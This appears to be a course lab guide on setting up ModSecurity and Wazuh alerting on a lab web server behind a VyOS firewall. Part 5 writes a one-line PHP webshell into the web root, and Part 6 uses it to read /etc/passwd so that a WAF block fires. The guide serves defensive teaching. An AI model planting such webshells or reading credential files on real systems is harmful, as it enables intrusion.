# Lab 5 — Wazuh + WAF

---

## Part 1 — Firewall Prep

<details>
<summary>Add established rule to WAN-to-DMZ (if missing)</summary>

```
configure
set firewall ipv4 name WAN-to-DMZ rule 1 action accept
set firewall ipv4 name WAN-to-DMZ rule 1 state established
set firewall ipv4 name WAN-to-DMZ rule 1 state related
commit
save
```

</details>

<details>
<summary>Add temporary rule 999 to DMZ-to-WAN for updates</summary>

```
configure
set firewall ipv4 name DMZ-to-WAN rule 999 action accept
set firewall ipv4 name DMZ-to-WAN rule 999 source address 172.16.50.3
commit
save
exit
```

</details>

---

## Part 2 — Install ModSecurity on web01

<details>
<summary>Install command</summary>

```bash
sudo dnf install mod_security mod_security_crs php php-common php-opcache php-cli php-gd php-curl php-mysqlnd -y
```

</details>

<details>
<summary>Remove rule 999 after install</summary>

```
configure
delete firewall ipv4 name DMZ-to-WAN rule 999
commit
save
exit
```

</details>

---

## Part 3 — Verify ModSecurity Loaded

<details>
<summary>Restart httpd and check module</summary>

```bash
sudo systemctl restart httpd
sudo httpd -M | grep security2
```

Expected output: `security2_module (shared)`

</details>

<details>
<summary>Find the Apache error_log</summary>

```bash
sudo grep -i errorlog /etc/httpd/conf/httpd.conf
sudo tail -f /etc/httpd/logs/error_log
```

</details>

---

## Part 4 — Test from rw01

<details>
<summary>Add temporary SSH rule on fw01 (WAN-to-DMZ)</summary>

```
configure
set firewall ipv4 name WAN-to-DMZ rule 20 action accept
set firewall ipv4 name WAN-to-DMZ rule 20 destination address 172.16.50.3
set firewall ipv4 name WAN-to-DMZ rule 20 destination port 22
set firewall ipv4 name WAN-to-DMZ rule 20 protocol tcp
commit
save
exit
```

</details>

<details>
<summary>Fix ModSecurity blocking IP-based URLs</summary>

If browsing to `http://172.16.50.3` returns 403, remove CRS rule 920350:

```bash
sudo bash -c 'echo "SecRuleRemoveById 920350" >> /etc/httpd/modsecurity.d/activated_rules/mod_security_crs.conf'
sudo systemctl restart httpd
```

</details>

---

## Part 5 — PHP Webshell

<details>
<summary>Deploy shell.php to web01</summary>

```bash
sudo bash -c 'echo "<?php system(\$_GET[\"cmd\"]); ?>" > /var/www/html/shell.php'
```

</details>

<details>
<summary>Execute commands via webshell from rw01</summary>

Browse to:
```
http://172.16.50.3/shell.php?cmd=/usr/bin/whoami
http://172.16.50.3/shell.php?cmd=/bin/hostname
```

> Use full paths — e.g. `/usr/bin/whoami` not just `whoami`

</details>

---

## Part 6 — Trigger ModSecurity Block

<details>
<summary>Attempt /etc/passwd read</summary>

Browse to:
```
http://172.16.50.3/shell.php?cmd=cat%20/etc/passwd
```

Expected result: **403 Forbidden** — ModSecurity blocks the request.

</details>

---

## Part 7 — Find Alert in error_log

<details>
<summary>Search error_log for the block event</summary>

```bash
sudo tail -100 /etc/httpd/logs/error_log | grep -i "modsec\|passwd"
```

</details>

---

## Part 8 — Find Alert in Wazuh

<details>
<summary>Locate ModSecurity events in dashboard</summary>

1. Browse to `https://172.16.200.10` from mgmt01
2. Go to **Security Events**
3. Filter by **Agent: web01**
4. Search `modsecurity`

Two event types will appear:
- 404 events from Apache access logs
- ModSecurity alerts (rule IDs in the 30400s range)

</details>

---

## Reflection

<details>
<summary>Notes and observations</summary>

- ModSecurity inspects Layer 7 traffic and blocks requests matching known attack signatures before they reach the application
- The OWASP Core Rule Set (CRS) flagged the `/etc/passwd` attempt as a sensitive file access
- Wazuh centralizes ModSecurity alerts alongside other host events for single-pane visibility
- VyOS cannot filter by hostname — only by IP, which is why a temporary wide-open rule was needed for updates

</details>